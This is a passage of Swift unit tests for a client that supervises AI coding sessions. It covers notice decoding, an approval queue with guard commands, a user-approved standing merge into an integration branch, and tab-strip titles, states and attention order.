        runner.expect(ProjectNotices.postable(String(repeating: "x", count: ProjectNotices.maxChars)) != nil, "exactly the limit")
        runner.expect(ProjectNotices.postable(String(repeating: "x", count: ProjectNotices.maxChars + 1)), equals: nil, "over the limit")
    }
    runner.test("the list decodes, and a malformed body is nil") {
        let json = #"{"notices":[{"id":"n-1","text":"hi","createdAt":"2026-11-11T10:00:00.000Z","expiresAt":"2026-11-12T10:00:00.000Z","author":"supervisor"}]}"#
        let list = ProjectNotices.decodeList(Data(json.utf8))
        runner.expect(list?.count, equals: 1, "one notice")
        runner.expect(list?.first.map(ProjectNotices.authorLabel), equals: "Supervisor", "author")
        runner.expect(ProjectNotices.decodeList(Data("nope".utf8)) == nil, "malformed")
    }
    runner.test("remaining names the largest whole unit") {
        let n = ProjectNotice(id: "n", text: "t", createdAt: "2026-11-11T10:00:00.000Z", expiresAt: "2026-11-12T10:00:00.000Z", author: "user")
        let start = ProjectNotices.date(n.createdAt)!
        runner.expect(ProjectNotices.remaining(n, now: start), equals: "1 d left", "a day")
        runner.expect(ProjectNotices.remaining(n, now: start.addingTimeInterval(20 * 3_600)), equals: "4 h left", "hours")
        runner.expect(ProjectNotices.remaining(n, now: start.addingTimeInterval(24 * 3_600 - 600)), equals: "10 min left", "minutes")
        runner.expect(ProjectNotices.remaining(n, now: start.addingTimeInterval(25 * 3_600)), equals: "expired", "expired")
        runner.expect(ProjectNotices.authorLabel(n), equals: "You", "user author")
    }
    runner.test("lifetimes are 1 hour, 24 hours and 7 days") {
        runner.expect(ProjectNoticeLifetime.allCases.map(\.hours), equals: [1, 24, 168], "hours")
    }
}

// ADR-0133 — the approved queue as values: the card, the workspace's view, the selection.
runner.suite("supervisor-queue") {
    let entriesCard = #"""
    {"items":[{"id":"i1","revision":1,"createdAt":"2026-11-11T10:00:00.000Z","sessionId":null,"kind":"queue",
      "escalatedBecause":{"code":"human-only","label":"Opening tabs from a list is the user's act"},
      "grounds":[],"actions":[{"id":"approve","label":"Approve all","role":"consent","recommended":true,"requiresExpanded":false},
                              {"id":"approve-subset","label":"Approve selected…","role":"edit","recommended":false,"requiresExpanded":false},
                              {"id":"dismiss","label":"Dismiss","role":"dismiss","recommended":false,"requiresExpanded":false}],
      "queue":{"kind":"entries","warnings":["This queue holds 6 entries and none names a scopeRef."],
        "entries":[{"id":"A","title":"Search","brief":"line 1\nline 2\nline 3\nline 4","posture":{"model":"claude-opus-5-5","thinkingMode":"high","permissionStrategy":"gated","mode":"plan"},"wider":["model"]},
                   {"id":"B","title":"Export","brief":"b","after":["A"],"scopeRef":{"path":"docs/plan.md","heading":"Wave 8"}},
                   {"id":"C","title":"Report","brief":"c"}]},
      "modeAtCreation":"shadow","state":"open","resolvedBy":null,"burstRank":0}]}
    """#
    func card() -> SupervisorQueueCard? { SupervisorInboxItem.decodeList(Data(entriesCard.utf8))?.first?.queue }

    runner.test("a queue item decodes its entries, warning and per-entry posture; other kinds carry no queue") {
        let c = card()
        runner.expect(c?.kind, equals: "entries", "kind")
        runner.expect(c?.entries?.map(\.id), equals: ["A", "B", "C"], "entries in the proposal's order")
        runner.expect(c?.entries?[0].wider, equals: ["model"], "the wider dimension is marked")
        runner.expect(c?.entries?[1].after, equals: ["A"], "after")
        runner.expect(c?.entries?[1].scopeRef?.heading, equals: "Wave 8", "scopeRef")
        runner.expect(c?.warnings?.count, equals: 1, "the no-scopeRef warning reaches the card")
        let plain = #"{"items":[{"id":"x","revision":1,"createdAt":"2026-11-11T10:00:00.000Z","sessionId":null,"kind":"confirm","escalatedBecause":{"code":"human-only","label":"l"},"grounds":[],"actions":[],"modeAtCreation":"shadow","state":"open"}]}"#
        runner.expect(SupervisorInboxItem.decodeList(Data(plain.utf8))?.first?.queue == nil, "no queue on a confirm")
    }
    runner.test("a guard card carries the whole command; a card kind this client does not know still decodes") {
        let long = "ssh runner true # " + String(repeating: "y", count: 400)
        let json = #"{"items":[{"id":"g","revision":1,"createdAt":"2026-11-11T10:00:00.000Z","sessionId":null,"kind":"queue","escalatedBecause":{"code":"human-only","label":"l"},"grounds":[],"actions":[],"queue":{"kind":"guard","command":"\#(long)","previous":"echo old"},"modeAtCreation":"shadow","state":"open"},{"id":"f","revision":1,"createdAt":"2026-11-11T10:00:00.000Z","sessionId":null,"kind":"queue-from-the-future","escalatedBecause":{"code":"human-only","label":"l"},"grounds":[],"actions":[],"queue":{"kind":"mystery"},"modeAtCreation":"shadow","state":"open"}]}"#
        let items = SupervisorInboxItem.decodeList(Data(json.utf8)) ?? []
        runner.expect(items.count, equals: 2, "both decode — an unknown kind is a string, not a crash")
        runner.expect(items[0].queue?.command, equals: long, "the command is not truncated")
        runner.expect(items[0].queue?.previous, equals: "echo old", "what it replaces")
        runner.expect(items[1].queue?.entries == nil && items[1].queue?.command == nil, "an unknown card kind carries nothing to act on")
        runner.expect(SupervisorInboxItem.glyph(forKind: "queue"), equals: "list.number", "queue glyph")
        runner.expect(SupervisorInboxItem.glyph(forKind: "queue-from-the-future"), equals: "hand.raised", "an unknown kind keeps the default glyph")
    }
    runner.test("the feed event decodes; an unknown event is still nil") {
        runner.expect(SupervisorFeedEvent.decode(name: "supervisor.queue", data: Data(#"{"projectId":"p","change":"approved"}"#.utf8)), equals: .queue(change: "approved"), "queue")
        runner.expect(SupervisorFeedEvent.decode(name: "supervisor.nonsense", data: Data("{}".utf8)) == nil, "unknown")
    }
    // ADR-0134 [6.6] — the standing merge.
    runner.test("merge: the feed event, the card and the view decode; unknown shapes do not crash") {
        runner.expect(SupervisorFeedEvent.decode(name: "supervisor.merge", data: Data(#"{"projectId":"p","change":"approved"}"#.utf8)), equals: .merge(change: "approved"), "merge event")
        let json = #"{"items":[{"id":"m","revision":1,"createdAt":"2026-11-11T10:00:00.000Z","sessionId":null,"kind":"queue","escalatedBecause":{"code":"human-only","label":"l"},"grounds":[],"actions":[],"queue":{"kind":"merge","proposal":{"target":"integration","gate":"pnpm test:full # long","timeoutMs":3000000,"holds":[{"pathGlob":"scripts/gate/**","window":{"from":"21:00","to":"07:00"}}],"validForHours":168,"timeZone":"Europe/Bucharest"},"replaces":{"target":"old","gate":"true"}},"modeAtCreation":"shadow","state":"open"}]}"#
        let items = SupervisorInboxItem.decodeList(Data(json.utf8)) ?? []
        runner.expect(items.count, equals: 1, "the merge card decodes")
        let p = items.first?.queue?.proposal
        runner.expect(p?.gate, equals: "pnpm test:full # long", "the gate command is whole")
        runner.expect(p?.holds.first?.window.to, equals: "07:00", "the hold window")
        runner.expect(items.first?.queue?.replaces?.target, equals: "old", "what it replaces")
        let lines = SupervisorMergePresentation.cardLines(p!, replaces: items.first?.queue?.replaces)
        runner.expect(lines.contains { $0.contains("never pushed, tagged or sent as a merge request") }, "the card says what it never does")
        runner.expect(lines.contains { $0.contains("scripts/gate/** only 21:00–07:00 (Europe/Bucharest)") }, "the zone is stated")
        runner.expect(lines.contains { $0.contains("50 minutes") }, "the time limit is stated")
        runner.expect(lines.contains { $0.contains("7 days") }, "the validity is stated")
        let view = #"{"authorisation":{"target":"integration","gate":"true","timeoutSeconds":600,"holds":[],"approvedAt":"2026-11-11T10:00:00.000Z","expiresAt":"2026-11-18T10:00:00.000Z","timeZone":"UTC","expired":false},"ended":null,"holds":[{"branch":"marvin/tab/a","reason":"wait","at":"2026-11-11T10:00:00.000Z","by":"supervisor"}],"branches":[{"branch":"marvin/tab/a","status":"merged","code":"merged","reason":"merged","at":"2026-11-11T10:00:00.000Z","prediction":"clean","gateExit":0,"commit":"abcdef0123456789","tab":"tab already closed","surprise":1},{"branch":"b","status":"from-the-future","code":"x","reason":"r","at":"2026-11-11T10:00:00.000Z"}],"running":null}"#
        let v = SupervisorMergeView.decode(Data(view.utf8))
        runner.expect(v?.authorisation?.gate, equals: "true", "authorisation")
        runner.expect(v?.branches.count, equals: 2, "branches, an unknown field ignored")
        runner.expect(SupervisorMergePresentation.rowState(v!.branches[1]).label, equals: "From the future", "an unknown status is said as it is")
        runner.expect(SupervisorMergePresentation.factsLine(v!.branches[0]), equals: "predicted clean · gate exit 0 · commit abcdef0123 · tab already closed", "facts")
        runner.expect(SupervisorMergePresentation.holdLine(v!.holds[0]), equals: "marvin/tab/a — held by the supervisor: wait", "who held what")
        runner.expect(SupervisorMergeView.decode(Data(#"{}"#.utf8))?.authorisation == nil, "an empty view is off")
    }
    runner.test("merge: the status line is shown at all times and says how it ended") {
        let now = ISO8601DateFormatter().date(from: "2026-11-11T10:00:00Z")!
        runner.expect(SupervisorMergePresentation.statusLine(nil, now: now), equals: "Standing merge: reading…", "reading")
        runner.expect(SupervisorMergePresentation.statusLine(SupervisorMergeView(), now: now), equals: "Standing merge: off — nothing merges without your click", "off")
        let a = SupervisorMergeView.Authorisation(target: "integration", gate: "g", timeoutSeconds: 60, holds: [], approvedAt: "2026-11-11T10:00:00Z", expiresAt: "2026-11-14T10:00:00Z", timeZone: "UTC", expired: false)
        runner.expect(SupervisorMergePresentation.statusLine(SupervisorMergeView(authorisation: a), now: now), equals: "Standing merge into integration · expires in 3 days", "on")
        let e = SupervisorMergeView.Ended(why: "revoked", at: "2026-11-11T10:00:00Z", target: "integration")
        runner.expect(SupervisorMergePresentation.statusLine(SupervisorMergeView(ended: e), now: now), equals: "Standing merge into integration: revoked — nothing merges without your click", "revoked")
        runner.expect(SupervisorMergePresentation.expiryText("2026-11-11T09:00:00Z", now: now), equals: "expired", "past")
        runner.expect(SupervisorMergePresentation.expiryText("2026-11-11T12:00:00Z", now: now), equals: "expires in 2 h", "hours")
    }
    runner.test("merge: the form checks what the server checks; holds parse line by line; bodies are the user's acts") {
        runner.expect(SupervisorMergePresentation.formError(target: "integration", gate: "make test", validDays: 7, timeoutMinutes: 90) == nil, "a good form")
        runner.expect(SupervisorMergePresentation.formError(target: " ", gate: "x", validDays: 7, timeoutMinutes: 90) != nil, "no target")
        runner.expect(SupervisorMergePresentation.formError(target: "marvin/tab/x", gate: "x", validDays: 7, timeoutMinutes: 90) != nil, "not a tab branch")
        runner.expect(SupervisorMergePresentation.formError(target: "t", gate: "", validDays: 7, timeoutMinutes: 90) != nil, "no gate")
        runner.expect(SupervisorMergePresentation.formError(target: "t", gate: "x", validDays: 15, timeoutMinutes: 90) != nil, "more than 14 days")
        runner.expect(SupervisorMergePresentation.formError(target: "t", gate: "x", validDays: 7, timeoutMinutes: 0) != nil, "timeout out of range")
        let ok = SupervisorMergePresentation.parseHolds("scripts/gate/** | 21:00-07:00\n\n docs/** | 09:00-17:30 ")
        runner.expect(ok.error == nil && ok.holds.count == 2, "two rules")
        runner.expect(ok.holds[1].window.to, equals: "17:30", "trimmed")
        for bad in ["no bar", "a | 9am-10pm", "a | 21:00-21:00", "| 21:00-07:00", "a | 25:00-07:00"] {
            runner.expect(SupervisorMergePresentation.parseHolds(bad).error != nil, "refused: \(bad)")
        }
        let body = SupervisorMergePresentation.proposeBody(projectId: "p", target: " integration ", gate: " make test ", validDays: 99, timeoutMinutes: 999, holds: ok.holds)
        runner.expect(body["action"] as? String, equals: "propose", "propose")
        runner.expect(body["target"] as? String, equals: "integration", "trimmed target")
        runner.expect(body["validForHours"] as? Int, equals: 14 * 24, "clamped to 14 days")
        runner.expect(body["timeoutSeconds"] as? Int, equals: 240 * 60, "clamped to 4 hours")
        runner.expect(SupervisorMergePresentation.revokeBody(projectId: "p")["action"] as? String, equals: "revoke", "revoke")
        runner.expect(SupervisorMergePresentation.releaseHoldBody(projectId: "p", branch: "b")["branch"] as? String, equals: "b", "release")
        runner.expect(SupervisorMergePresentation.retryBody(projectId: "p")["action"] as? String, equals: "retry", "retry")
    }
    runner.test("merge: a fast-forward waiting for the checkout is named, with the pass's own words") {
        let w = SupervisorMergeView.Branch(branch: "b", status: "waiting", code: "checkout-busy", reason: "tested and ready — waiting to fast-forward integration: uncommitted changes", at: "2026-11-11T10:00:00Z", prediction: nil, gateExit: 0, commit: nil, report: nil, reported: nil, tab: nil)
        let v = SupervisorMergeView(branches: [w])
        runner.expect(SupervisorMergePresentation.waitingForCheckout(v)?.branch, equals: "b", "found")
        runner.expect(SupervisorMergePresentation.rowState(w).label, equals: "Waiting", "waiting")
        runner.expect(SupervisorMergePresentation.summary(v), equals: "0 merged · 1 waiting or held", "summary")
    }
    runner.test("selection: all by default, order is the card's, a subset names its ids, orphans block approval") {
        var s = SupervisorQueueSelection(card: card()!)
        runner.expect(s.isAll, "all ticked at first")
        runner.expect(s.action.actionId, equals: "approve", "the whole list is one action")
        runner.expect(s.buttonTitle, equals: "Approve all (3)", "title")
        s.toggle("C"); s.toggle("A")
        runner.expect(s.isAll == false, "a subset")
        runner.expect(s.orphans, equals: ["B"], "B comes after A, which is not ticked")
        runner.expect(s.canApprove == false, "an entry that would never open cannot be approved")
        s.toggle("A")
        runner.expect(s.canApprove, "ticking the predecessor lifts it")
        runner.expect(s.action.actionId, equals: "approve-subset", "a subset is its own action")
        runner.expect(s.action.edits?["ids"] as? [String], equals: ["A", "B"], "ids in the card's order, however they were ticked")
        runner.expect(s.buttonTitle, equals: "Approve 2 of 3", "subset title")
        s.toggle("nope")
        runner.expect(s.count, equals: 2, "an id that is not on the card is ignored")
        s.toggle("A"); s.toggle("B")
        runner.expect(s.canApprove == false, "nothing ticked approves nothing")
    }
    let queueJSON = #"""
    {"cap":3,"effectiveCap":1,"capLowered":{"from":3,"to":1,"reason":"the test machine is unreachable","at":"2026-11-11T10:00:00.000Z"},
     "guard":{"command":"ssh runner true","approvedAt":"2026-11-11T09:00:00.000Z"},
     "guardLast":{"at":"2026-11-11T10:01:00.000Z","ok":false,"exitCode":7,"timedOut":false},
     "entries":[
      {"id":"D","title":"Old one","briefHead":"d","status":"opened","position":null,"after":[],"scopeRef":null,"wider":[],"approvedAt":"2026-11-10T10:00:00.000Z","expiresAt":"2026-11-17T10:00:00.000Z","openedAt":"2026-11-10T11:00:00.000Z","openedSessionId":"s1","hold":null,"blocked":null},
      {"id":"B","title":"Export","briefHead":"b","status":"queued","position":2,"after":["A"],"scopeRef":null,"wider":[],"approvedAt":"2026-11-11T09:00:00.000Z","expiresAt":"2026-11-18T09:00:00.000Z","openedAt":null,"openedSessionId":null,"hold":null,"blocked":{"code":"after","reason":"waiting for \"A\" (marvin/tab/a) to be merged","at":"2026-11-11T10:00:00.000Z"}},
      {"id":"A","title":"Search","briefHead":"a","status":"queued","position":1,"after":[],"scopeRef":null,"wider":[],"approvedAt":"2026-11-11T09:00:00.000Z","expiresAt":"2026-11-18T09:00:00.000Z","openedAt":null,"openedSessionId":null,"hold":null,"blocked":null},
      {"id":"C","title":"Report","briefHead":"c","status":"queued","position":3,"after":[],"scopeRef":{"path":"docs/plan.md","heading":"Wave 8"},"wider":[],"approvedAt":"2026-11-11T09:00:00.000Z","expiresAt":"2026-11-18T09:00:00.000Z","openedAt":null,"openedSessionId":null,"hold":{"reason":"the plan deferred it","at":"2026-11-11T10:00:00.000Z"},"blocked":null},
      {"id":"E","title":"Stuck","briefHead":"e","status":"failed","position":null,"after":[],"scopeRef":null,"wider":[],"approvedAt":"2026-11-11T08:00:00.000Z","expiresAt":"2026-11-18T08:00:00.000Z","openedAt":null,"openedSessionId":null,"hold":null,"blocked":{"code":"interrupted","reason":"an earlier opening did not finish","at":"2026-11-11T10:00:00.000Z"}}]}
    """#
    runner.test("the queue view decodes (the guard key is a Swift keyword) and says order, cap, guard and every hold") {
        let q = SupervisorQueueView.decode(Data(queueJSON.utf8))!
        runner.expect(q.guardRef?.command, equals: "ssh runner true", "the guard command, whole")
        runner.expect(SupervisorQueuePresentation.capLine(q), equals: "Cap 3 · lowered to 1: the test machine is unreachable", "a lowered cap names the alarm")
        runner.expect(SupervisorQueuePresentation.guardLine(q), equals: "Last run: exit 7 — the queue is held.", "the guard's last run")
        runner.expect(SupervisorQueuePresentation.summary(q), equals: "3 queued · 2 held", "summary")
        runner.expect(SupervisorQueuePresentation.ordered(q.entries).map(\.id), equals: ["A", "B", "C", "E", "D"], "pending in approval order, then the settled")
        let states = Dictionary(uniqueKeysWithValues: q.entries.map { ($0.id, SupervisorQueuePresentation.rowState($0)) })
        runner.expect(states["A"]?.label, equals: "Next", "the first free entry is next")
        runner.expect(states["B"]?.label, equals: "Waiting", "after is a wait")
        runner.expect(states["B"]?.reason, equals: #"Waiting for "A" (marvin/tab/a) to be merged"#, "with its reason")
        runner.expect(states["C"]?.label, equals: "Held", "a supervisor hold")
        runner.expect(states["C"]?.reason, equals: "the plan deferred it", "reads the hold's reason")
        runner.expect(states["E"]?.tone, equals: .needsYou, "a failed opening needs the user")
        runner.expect(states["D"]?.label, equals: "Opened", "opened")
    }
    runner.test("an unlowered cap, an absent guard and an empty queue read plainly") {
        let q = SupervisorQueueView(cap: 1)
        runner.expect(SupervisorQueuePresentation.capLine(q), equals: "Cap 1", "plain cap")
        runner.expect(SupervisorQueuePresentation.guardLine(q), equals: "No guard command. Tabs open as soon as a slot is free.", "no guard")
        runner.expect(SupervisorQueuePresentation.summary(q), equals: "Nothing queued", "empty")
        runner.expect(SupervisorQueueView.decode(Data("nope".utf8)) == nil, "malformed")
    }
    runner.test("the user's cap steps within 0…20 and the bodies carry only the user's own settings") {
        runner.expect(SupervisorQueuePresentation.steppedCap(20, by: 1), equals: 20, "ceiling")
        runner.expect(SupervisorQueuePresentation.steppedCap(0, by: -1), equals: 0, "floor")
        let cap = SupervisorQueuePresentation.capBody(projectId: "p", cap: 99)
        runner.expect(cap["cap"] as? Int, equals: 20, "clamped")
        runner.expect(cap["action"] as? String, equals: "cap", "action")
        runner.expect(SupervisorQueuePresentation.proposeGuardBody(projectId: "p", command: "  true \n")["command"] as? String, equals: "true", "trimmed; it raises a card, it sets nothing")
        let actions = [SupervisorQueuePresentation.restoreCapBody(projectId: "p"), SupervisorQueuePresentation.releaseBody(projectId: "p", id: "A"), SupervisorQueuePresentation.removeBody(projectId: "p", id: "A")].compactMap { $0["action"] as? String }
        runner.expect(actions, equals: ["restore-cap", "release", "remove"], "no body approves an entry — that is the card's click")
    }
}

runner.suite("session-finished-review") {
    func entry(_ f: (inout SessionEntry) -> Void) -> SessionEntry { var e = SessionEntry(id: "s"); f(&e); return e }
    let t0 = Date(timeIntervalSince1970: 1_000_000)
    runner.test("an unreviewed turn that ended with a result is finished; once reviewed it is done or idle as before") {
        let scopeMet = entry { $0.isDone = true; $0.lastOutcome = .completed }
        runner.expect(SessionRowStateDeriver.derive(scopeMet, unreviewed: true), equals: SessionRowState.finished, "scope met, unreviewed")
        runner.expect(SessionRowStateDeriver.derive(scopeMet, unreviewed: false), equals: SessionRowState.done, "scope met, reviewed")
        let plain = entry { $0.lastOutcome = .completed }
        runner.expect(SessionRowStateDeriver.derive(plain, unreviewed: true), equals: SessionRowState.finished, "a completed turn is a result too")
        runner.expect(SessionRowStateDeriver.derive(plain, unreviewed: false), equals: SessionRowState.idle, "reviewed, idle")
        runner.expect(SessionRowStateDeriver.derive(plain), equals: SessionRowState.idle, "the default asks for nothing new")
    }
    runner.test("everything with its own action outranks finished, and a stopped turn is not a result") {
        runner.expect(SessionRowStateDeriver.derive(entry { $0.lastOutcome = .completed; $0.liveTurnId = "t" }, unreviewed: true), equals: SessionRowState.working, "live")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.lastOutcome = .completed; $0.waitingOn = .init(kind: "job") }, unreviewed: true), equals: SessionRowState.waiting, "waiting")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.lastOutcome = .error }, unreviewed: true), equals: SessionRowState.failed, "failed")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.lastOutcome = .error; $0.interrupted = true }, unreviewed: true), equals: SessionRowState.interrupted, "interrupted")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.lastOutcome = .completed; $0.attention = .init(kind: "prose-question", excerpt: "?") }, unreviewed: true), equals: SessionRowState.needsYou(1), "a question")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.lastOutcome = .cancelled }, unreviewed: true), equals: SessionRowState.idle, "Stop is not a result")
        runner.expect(SessionRowStateDeriver.derive(entry { _ in }, unreviewed: true), equals: SessionRowState.idle, "nothing ever ran")
    }
    runner.test("finished sorts after failed and before waiting, and never folds into the idle group") {
        let ranks = [SessionRowState.done, .idle, .waiting, .finished, .failed].sorted { $0.sortRank < $1.sortRank }
        runner.expect(ranks == [.failed, .finished, .waiting, .idle, .done], "ordering")
        runner.expect(!SessionRowState.finished.isIdle, "not idle")
        let now = Date(timeIntervalSince1970: 10_000)
        let rows = (0..<6).map { SessionIdleCollapse.Row(id: "f\($0)", state: .finished, idleSince: now.addingTimeInterval(-9_999)) }
        runner.expect(SessionIdleCollapse.partition(rows, selected: nil, now: now, expanded: false).collapsed.isEmpty, "six old finished rows all stay")
    }
    runner.test("the rule: a turn that ended after the last look, and after the feature began, is unreviewed") {
        let base = t0
        runner.expect(FinishedReview.isUnreviewed(lastTurnAt: t0.addingTimeInterval(60), reviewedAt: nil, baseline: base), "never looked")
        runner.expect(!FinishedReview.isUnreviewed(lastTurnAt: t0.addingTimeInterval(60), reviewedAt: t0.addingTimeInterval(60), baseline: base), "looked at the moment it ended")
        runner.expect(!FinishedReview.isUnreviewed(lastTurnAt: t0.addingTimeInterval(60), reviewedAt: t0.addingTimeInterval(500), baseline: base), "looked later")
        runner.expect(FinishedReview.isUnreviewed(lastTurnAt: t0.addingTimeInterval(600), reviewedAt: t0.addingTimeInterval(500), baseline: base), "ended again after the look")
        runner.expect(!FinishedReview.isUnreviewed(lastTurnAt: t0.addingTimeInterval(-3_600), reviewedAt: nil, baseline: base), "ended before this build: the owner has not been asked to review it")
        runner.expect(!FinishedReview.isUnreviewed(lastTurnAt: t0, reviewedAt: nil, baseline: base), "at the baseline exactly counts as before")
        runner.expect(!FinishedReview.isUnreviewed(lastTurnAt: nil, reviewedAt: nil, baseline: base), "no end time, no claim")
    }
    runner.test("the fleet counts finished tabs and says so, but the minimal form stays about what needs a person") {
        let c = SessionFleet.counts([.finished, .finished, .working, .done])
        runner.expect(c, equals: FleetCounts(total: 4, working: 1, waiting: 0, needsYou: 0, finished: 2), "counted")
        runner.expect(SessionFleet.summary(c, detail: .full), equals: "4 tabs \u{B7} 1 working \u{B7} 2 finished", "full")
        runner.expect(SessionFleet.summary(c, detail: .compact), equals: "1 working \u{B7} 2 finished", "compact")
        runner.expect(SessionFleet.summary(c, detail: .minimal), equals: "", "minimal is silent unless someone is needed")
        let all = FleetCounts(total: 9, working: 1, waiting: 3, needsYou: 1, finished: 2)
        runner.expect(SessionFleet.summary(all, detail: .full), equals: "9 tabs \u{B7} 1 working \u{B7} 3 waiting \u{B7} 1 needs you \u{B7} 2 finished", "everything, in the order of urgency")
    }
}

runner.suite("session-tab-strip") {
    runner.test("a heading, emphasis and list marks are not part of a title") {
        runner.expect(SessionTabTitle.display("# PAGE-SIZE-LIMIT \u{2014} page size limit more than one full suite", maxLength: 24), equals: "PAGE-SIZE-LIMIT \u{2014} page\u{2026}", "heading, cut at a word")
        runner.expect(SessionTabTitle.display("Fix the login bug"), equals: "Fix the login bug", "short stays")
        runner.expect(SessionTabTitle.display("> **Fix** the `thing`"), equals: "Fix the thing", "quote, bold, code")
        runner.expect(SessionTabTitle.display("## 1. Plan the release"), equals: "Plan the release", "heading and number")
        runner.expect(SessionTabTitle.display("- [ ] write tests"), equals: "write tests", "checkbox")
    }
    runner.test("the first line with words names the tab") {
        runner.expect(SessionTabTitle.display("\n\n# Title\nbody text"), equals: "Title", "blank lines skipped")
        runner.expect(SessionTabTitle.display("---\n===\nreal words"), equals: "real words", "rules are not words")
        runner.expect(SessionTabTitle.display("###"), equals: "", "nothing to name it by")
        runner.expect(SessionTabTitle.display(""), equals: "", "empty")
    }
    runner.test("a path is its file name; other slashes are left alone") {
        runner.expect(SessionTabTitle.display("briefs/v2/ux-settings-pages.md"), equals: "ux settings pages", "relative path")
        runner.expect(SessionTabTitle.display("Read briefs/v2/page-size-limit.md and do it", maxLength: 60), equals: "Read page size limit and do it", "inside a sentence")
        runner.expect(SessionTabTitle.display("/Users/someone/proj/docs/plans/supervisor.md please"), equals: "supervisor please", "absolute path")
        runner.expect(SessionTabTitle.display("~/notes.md"), equals: "notes", "home path")
        runner.expect(SessionTabTitle.display("choose and/or either"), equals: "choose and/or either", "and/or is not a path")
        runner.expect(SessionTabTitle.display("see https://example.com/a/b now", maxLength: 60), equals: "see https://example.com/a/b now", "a URL is not a path")
    }
    runner.test("a cut lands on a word, drops dangling separators, and never exceeds the limit") {
        runner.expect(SessionTabTitle.display("aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", maxLength: 10), equals: "aaaaaaaaa\u{2026}", "one long word is cut hard")
        runner.expect(SessionTabTitle.display("alpha beta \u{2014} gamma delta", maxLength: 13), equals: "alpha beta\u{2026}", "no dash left hanging")
        runner.expect(SessionTabTitle.display("exactly ten", maxLength: 11), equals: "exactly ten", "fits exactly")
    }
    runner.test("tabs share the width, never get narrower than the minimum, and say when they run past the edge") {
        runner.expect(TabStripLayout.metrics(tabCount: 3, available: 800), equals: TabStripLayout.Metrics(tabWidth: 190, fitsAll: true), "few tabs are capped")
        runner.expect(TabStripLayout.metrics(tabCount: 5, available: 800), equals: TabStripLayout.Metrics(tabWidth: 156, fitsAll: true), "shared")
        runner.expect(TabStripLayout.metrics(tabCount: 14, available: 754), equals: TabStripLayout.Metrics(tabWidth: 128, fitsAll: false), "fourteen tabs scroll at the minimum")
        runner.expect(TabStripLayout.metrics(tabCount: 0, available: 500).fitsAll, "no tabs fit")
        runner.expect(TabStripLayout.metrics(tabCount: 4, available: 0), equals: TabStripLayout.Metrics(tabWidth: 128, fitsAll: false), "no width yet")
    }
    runner.test("only tabs that need the person are pinned, only when the strip scrolls, and in strip order") {
        let tabs: [(id: String, state: SessionRowState)] = [("a", .idle), ("b", .needsYou(1)), ("c", .working), ("d", .needsYou(2)), ("e", .failed), ("f", .needsYou(1)), ("g", .needsYou(1))]
        runner.expect(TabStripLayout.pinned(tabs, fitsAll: true), equals: [], "everything is visible already")
        runner.expect(TabStripLayout.pinned(tabs, fitsAll: false), equals: ["b", "d", "f"], "needs-you only, capped at three")
        runner.expect(TabStripLayout.pinned(tabs, fitsAll: false, limit: 5), equals: ["b", "d", "f", "g"], "limit is a parameter")
        runner.expect(TabStripLayout.pinned([("x", .failed), ("y", .waiting)], fitsAll: false), equals: [], "none needs the person")
    }
    runner.test("every state has a symbol and words, and a wait says how long") {
        let now = Date(timeIntervalSince1970: 2_000_000)
        let states: [SessionRowState] = [.needsYou(1), .working, .interrupted, .failed, .waiting, .finished, .done, .idle, .draft]
        runner.expect(Set(states.map { SessionStateLabel.symbol($0) }).count, equals: states.count, "one symbol per state")
        runner.expect(states.allSatisfy { !SessionStateLabel.symbol($0).isEmpty && !SessionStateLabel.caption($0, waitingSince: nil, now: now).isEmpty }, "none is blank")
        runner.expect(SessionStateLabel.caption(.waiting, waitingSince: now.addingTimeInterval(-46 * 60), now: now), equals: "waiting 46 min", "wait with age")
        runner.expect(SessionStateLabel.caption(.waiting, waitingSince: nil, now: now), equals: "waiting", "wait without a start")
        runner.expect(SessionStateLabel.caption(.needsYou(1), waitingSince: nil, now: now), equals: "needs you", "one")
        runner.expect(SessionStateLabel.caption(.needsYou(3), waitingSince: nil, now: now), equals: "needs you (3)", "several")
        runner.expect(SessionStateLabel.caption(.finished, waitingSince: nil, now: now), equals: "finished, not reviewed", "finished")
    }
}

runner.suite("session-attention-order") {
    let t = Date(timeIntervalSince1970: 3_000_000)
    func c(_ id: String, _ s: SessionRowState, wait: Double? = nil, ended: Double? = nil) -> AttentionCandidate {
        AttentionCandidate(id: id, state: s, waitingSince: wait.map { t.addingTimeInterval($0) }, endedAt: ended.map { t.addingTimeInterval($0) })
    }
    runner.test("a question first, then failed or cut off, then a result nobody has seen, then the longest wait") {
        let tabs = [c("wait-new", .waiting, wait: -60), c("fin", .finished, ended: -10), c("idle", .idle), c("fail", .failed),
                    c("ask", .needsYou(1)), c("wait-old", .waiting, wait: -3_000), c("cut", .interrupted), c("work", .working), c("done", .done)]
        runner.expect(SessionAttentionOrder.ordered(tabs), equals: ["ask", "fail", "cut", "fin", "wait-old", "wait-new"], "priority order; idle, working and done are not on it")
    }
    runner.test("inside a tier the strip order holds, except finished (oldest first) and waiting (longest first)") {
        let tabs = [c("q2", .needsYou(1)), c("q1", .needsYou(3)), c("f-new", .finished, ended: -5), c("f-old", .finished, ended: -500), c("f-none", .finished),
                    c("w-none", .waiting), c("w-old", .waiting, wait: -900), c("w-new", .waiting, wait: -30)]
        runner.expect(SessionAttentionOrder.ordered(tabs), equals: ["q2", "q1", "f-old", "f-new", "f-none", "w-old", "w-new", "w-none"], "tiers")
    }
    runner.test("one press goes to the next on the list, wraps, and starts at the top from a tab that is not on it") {
        let tabs = [c("a", .needsYou(1)), c("b", .failed), c("c", .waiting, wait: -100), c("z", .idle)]
        runner.expect(SessionAttentionOrder.next(after: "a", in: tabs), equals: "b", "next")
        runner.expect(SessionAttentionOrder.next(after: "b", in: tabs), equals: "c", "next again")
        runner.expect(SessionAttentionOrder.next(after: "c", in: tabs), equals: "a", "wraps")
        runner.expect(SessionAttentionOrder.next(after: "z", in: tabs), equals: "a", "from an idle tab: the most urgent")
        runner.expect(SessionAttentionOrder.next(after: nil, in: tabs), equals: "a", "nothing selected")
        runner.expect(SessionAttentionOrder.next(after: "gone", in: tabs), equals: "a", "an id that is not a tab")
    }
    runner.test("nothing to visit: no list, and the only tab on it being the current one, answer nil") {
        runner.expect(SessionAttentionOrder.next(after: "a", in: []), equals: nil, "no tabs")
